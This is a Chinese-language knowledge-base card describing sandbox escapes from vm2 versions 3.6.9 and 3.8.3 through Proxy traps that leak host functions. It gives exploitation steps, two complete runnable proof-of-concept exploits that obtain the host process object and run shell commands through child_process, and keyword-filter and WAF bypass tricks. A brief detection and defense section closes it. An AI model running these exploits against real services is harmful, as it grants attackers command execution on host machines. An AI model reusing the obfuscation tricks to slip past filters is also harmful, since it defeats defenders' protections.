---
id: binary-pwn-sandbox-escape-vm2-proxy-error-object-breakout
title: vm2 v3.6.9/v3.8.3 Proxy 异常对象逃逸：Object.defineProperty+getPrototypeOf 抛 Buffer.from 或 getOwnPropertyDescriptor 抛箭头函数，catch 到宿主函数后取 process 执行命令
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: vm2-proxy-error-object-cross-realm-breakout
tags:
- javascript
- nodejs
- vm2
- sandbox-escape
- proxy
- cross-realm
- error-object
- buffer
- arrow-function
- child-process
- rce
cve: []
affected_versions: v3.6.9、v3.8.3（原文标记 breakout 的版本）
severity: critical
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V946
  verified_at: '2026-11-18T03:00:40+08:00'
  notes: '已对照原文与全部11图核对：v3.6.9(Object.defineProperty+Proxy.getPrototypeOf 二次 throw Buffer.from→e.constructor(''return process''))与 v3.8.3(Buffer.from+getOwnPropertyDescriptor throw 箭头函数→e(()=>{})取process)两段PoC与原文逐行一致；vm2识别(错误栈含 node_modules/vm2/lib/main.js VM.run 帧，图10)与vm2拦截constructor.constructor返回Proxy(图09)一致；相关模板嵌套/转义变体与原文一致。affected_versions=''v3.6.9、v3.8.3（原文标记 breakout 的版本）''为原文明确标记，未猜测。force 判重成立：既有 binary-pwn-sandbox-escape-vm2-2019-10761-buffer-write-recursion-error 为 Buffer.prototype.write 伪造this+递归栈耗尽原语(CVE-2019-10761 <=3.6.10)，与本卡 Proxy trap 抛宿主函数原语不同，且 v3.8.3(issue #225)不在该卡区间、库内亦无对应卡；dedup 虽给 likely_duplicate(0.945)系同产品同sink的根因相似，非同一条利用链，卡内已互链。未验证点：v3.6.9 机制描述(defineProperty 属性描述符检查触发 getPrototypeOf 两次)为从PoC反推，原文未展开；worker notes 图号对照轻微错位(04 readdir/05 writeFile/06 vm.createContext)，卡内未引用图号不影响。未执行PoC。'
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-vm2-proxy-error-object-breakout/
draft: false
kb_aliases:
- vm2 v3.6.9 breakout
- vm2 v3.8.3 breakout
- vm2 Proxy 异常逃逸
- Object.defineProperty Buffer.from 逃逸
- vm2 箭头函数未处理
- vm2 版本识别
---

## 一句话结论

vm2 用 Proxy 拦截沙箱内对 `constructor`/`__proto__` 的访问，但宿主内建对象（Buffer 等）在 Proxy trap 路径上产生的异常对象/回调函数没有被正确 bridge 回沙箱：v3.6.9 中在 `Buffer.from("")` 上用 `Object.defineProperty` 设置一个 `getPrototypeOf` trap 二次抛出的 Proxy，其 trap 里 `throw Buffer.from` 抛出的宿主函数对象 e 落到 `catch`，`e.constructor("return process")()` 直接取到宿主 `process`；v3.8.3 中 `Buffer.from(new Proxy(...))` 的 `getOwnPropertyDescriptor` trap 抛出箭头函数 `f=>f.constructor("return process")()`，vm2 未正确处理箭头函数，`catch` 到的 e 调用 `e(()=>{})` 即返回宿主 `process`。两者随后都经 `process.mainModule.require("child_process").execSync(...)` 在宿主机执行命令。沙箱版本可用"制造报错看异常栈是否出现 node_modules/vm2/lib/main.js"识别。

## 原理

- **vm2 的防护模型**：vm2 在 Node.js 原生 `vm` 之上包装沙箱，用 Proxy 拦截沙箱代码对敏感属性（`constructor`、`__proto__` 等）的读取，并在 `sandbox.js` 中过滤 `setTimeout`/`setInterval` 等危险函数；沙箱代码以匿名函数形式在隔离 context 中执行，正常的 `this.constructor.constructor` 路径会被代理拦截（访问属性返回 `[Function (anonymous)]` 包装或抛异常）。
- **逃逸根因（跨 Realm 对象泄漏）**：vm2 的边界依赖"Guest 能拿到的所有对象都经过包装"。但宿主内建函数（`Buffer.from`、`Buffer.prototype.*`）在 Proxy trap 回调中抛出的**异常对象**或**回调函数**来自宿主 Realm，vm2 若未对该异常对象/函数再次包装，Guest 的 `catch` 就能直接拿到宿主对象；对宿主函数取 `constructor` 得到宿主 `Function` 构造器，`Function("return process")()` 即取回宿主 `process`——这是所有此类逃逸最后共用的能力放大器。
- **v3.6.9 PoC 的机制**：`Object.defineProperty(Buffer.from(""), "", { value: new Proxy({}, { getPrototypeOf(target){ if(this.t) throw Buffer.from; this.t=true; return Object.getPrototypeOf(target); } }) })`。`Object.defineProperty` 在检查属性描述符时会对 value 做原型检查，触发 Proxy 的 `getPrototypeOf` trap；trap 第一次返回原型（`this.t=true`），第二次（或后续重入）`throw Buffer.from` 把宿主 `Buffer.from` 函数作为异常抛出。vm2 没有清洗该异常对象，`catch(e)` 中的 `e` 就是宿主函数 `Buffer.from`，`e.constructor` 是宿主 `Function`，`e.constructor("return process")()` 返回宿主进程对象。
- **v3.8.3 PoC 的机制**：`Buffer.from(new Proxy({}, { getOwnPropertyDescriptor(){ throw f=>f.constructor("return process")(); } }))`。`Buffer.from` 读取对象属性描述符时触发 trap，trap 抛出一个**箭头函数** `f=>f.constructor("return process")()`；vm2 对箭头函数的包装不完整，异常对象 e（即该箭头函数）从宿主 Realm 漏回沙箱。`e(()=>{})` 以空箭头函数为参数调用它：`f.constructor` 为宿主 `Function`，`Function("return process")()` 返回宿主 `process`。
- **与"正常路径被拦"的区别**：直接在沙箱执行 `this.constructor.constructor('return process')()` 会被 vm2 的 Proxy 拦截（抛出包装后的 Proxy 对象）；上述两个 PoC 绕过的不是属性访问检查本身，而是"异常对象/回调穿越边界时未再包装"这一清洗缺口。
- **vm2 版本识别**：把一个必然抛错的表达式（如 `this.constructor.constructor('return this.process.config')()`）作为不可信代码提交，若响应/错误页出现 `at VM.run (.../node_modules/vm2/lib/main.js...)`、`at ContextifyScript.Script.runInContext (vm.js...)` 等栈帧，说明服务端使用 vm2 而非裸 `vm`；再结合报错内容判断版本行为。
- **为什么能成功**：Node.js 的 Buffer 处理、属性描述符检查等操作发生在宿主 Realm 的内建代码中，这些代码执行的 trap 回调与抛出的错误天然携带宿主对象；只要 vm2 的包装逻辑在任一条这样的隐式路径上有遗漏，逃逸即可复现。

## 触发条件

- 目标服务使用 vm2（`new VM().run(untrusted)` 或等价封装）执行攻击者可控的 JavaScript（在线 JS 沙箱、CTF 题目、Web 应用的脚本/表达式功能）。
- vm2 版本为 v3.6.9 或 v3.8.3（原文标记的 breakout 版本；对应修复版本之后失效）。
- 攻击者可以向沙箱提交任意代码，且沙箱内 `Buffer` 可用（vm2 默认允许访问部分宿主内建对象）。
- 逃逸后要执行系统命令还需宿主 `process.mainModule` 可用（CommonJS 入口；ESM 下需换其他路径）。

## 利用步骤

1. **识别 vm2**：提交会抛错的代码（如 `this.constructor.constructor('return this.process.config')()`），观察错误栈是否含 `node_modules/vm2/lib/main.js` 的 `VM.run` 帧；同时观察普通 `this.constructor.constructor` 路径是否被拦截（返回 Proxy/匿名函数包装）。
2. **按版本选 PoC**：v3.6.9 用 `Object.defineProperty` + `Proxy.getPrototypeOf` 抛 `Buffer.from`；v3.8.3 用 `Buffer.from(Proxy)` + `getOwnPropertyDescriptor` 抛箭头函数（见 PoC）。
3. **取宿主 process**：`catch(e)` 后执行 `e.constructor("return process")()` 或 `e(()=>{})`，得到宿主 `process` 对象。
4. **执行命令并回显**：`process.mainModule.require("child_process").execSync("whoami").toString()`；把结果 return 给 `vm.run` 的返回值或写入可回显位置。

## PoC

v3.6.9：

```js
"use strict";
const {VM} = require('vm2');
const untrusted = `
var process;
try{
Object.defineProperty(Buffer.from(""),"",{
    value:new Proxy({},{
        getPrototypeOf(target){
            if(this.t)
                throw Buffer.from;
            this.t=true;
            return Object.getPrototypeOf(target);
        }
    })
});
}catch(e){
    process = e.constructor("return process")();
}
process.mainModule.require("child_process").execSync("whoami").toString()
`;
try{
    console.log(new VM().run(untrusted));
}catch(x){
    console.log(x);
}
```

v3.8.3：

```js
"use strict";
const {VM} = require('vm2');
const untrusted = '(' + function(){
    try{
        Buffer.from(new Proxy({}, {
            getOwnPropertyDescriptor(){
                throw f=>f.constructor("return process")();
            }
        }));
    }catch(e){
        return e(()=>{}).mainModule.require("child_process").execSync("whoami").toString();
    }
}+')()';
try{
    console.log(new VM().run(untrusted));
}catch(x){
    console.log(x);
}
```

vm2 版本识别（错误栈含 `node_modules/vm2/lib/main.js` 的 `VM.run` 帧即确认为 vm2）：

```text
Error
  at vm.js:1:1
  at ContextifyScript.Script.runInContext (vm.js:59:29)
  at VM.run (/usr/src/app/node_modules/vm2/lib/main.js:208:72)
  at /usr/src/app/server.js:21:20
  ...
```

## 变体与关联

- **变体（关键字过滤下的 payload 构造）**：同一逃逸思路在 WAF/黑名单场景可改写属性名与 API 名——模板字符串嵌套拆词（如 `` `${`${`protot`}ype`}` `` 拼成 `prototype`）、`\x` / `\u` 十六进制转义（`"execS\x79\x6e\x63"` 即 `execSync`）、字符串拼接（`'exe'+'cSync'`）。CTF 实战（vm2 + 关键字过滤）中曾用 `TypeError` 原型挂 getter 再触发 `Object.preventExtensions(Buffer.from(''))` 抛宿主错误的变体，配合模板嵌套绕过 `prototype/constructor/process/require/child_process/execSync` 等关键词。
- **关联**：[[binary-pwn-sandbox-escape-vm2-2019-10761-buffer-write-recursion-error]]（vm2 跨 Realm 异常逃逸的另一个 PoC：Buffer.prototype.write 伪造 this + 递归栈耗尽；与本卡同根因不同触发）、[[binary-pwn-sandbox-escape-vm2-cross-realm-implicit-call]]（跨 Realm 隐式调用逃逸综述）、[[binary-pwn-sandbox-escape-nodejs-vm-constructor-constructor]]（原生 vm 的 this.constructor.constructor 逃逸，vm2 正是为拦截它而引入）、[[web-nodejs-js-keyword-regex-string-construction-bypass]]（字符串构造绕过关键字）。
- **边界**：修复版本后的 vm2 对这些路径重新包装/拦截后本卡 PoC 失效；沙箱禁用了 Buffer、限制了 `process.mainModule`（ESM）、或使用 isolated-vm 等真隔离运行时则链不成立；vm2 后续仍不断出现新逃逸（跨 Realm 隐式调用类），不能视为安全边界。

## 检测与防御

- **防御**：不要把 vm2 当作运行不可信代码的安全边界；需要隔离时使用进程/容器级隔离（isolated-vm、独立沙箱服务、seccomp 容器）；无法替换时升级到最新 vm2 并关注其持续披露的逃逸 CVE。
- **检测**：沙箱提交内容中出现 `Buffer.from` + `Proxy`、`Object.defineProperty` + `getPrototypeOf`/`getOwnPropertyDescriptor`、`constructor("return process")`、`mainModule.require("child_process")` 等特征；沙箱进程异常地派生子进程或执行 shell；错误页暴露 `node_modules/vm2` 路径（同时说明版本对外可见，应关闭详细错误回显）。
- **加固**：关闭详细异常回显、限制沙箱进程的系统权限（非 root、无 shell 或 seccomp 限制 execve）、对沙箱输入做长度与 API 白名单。
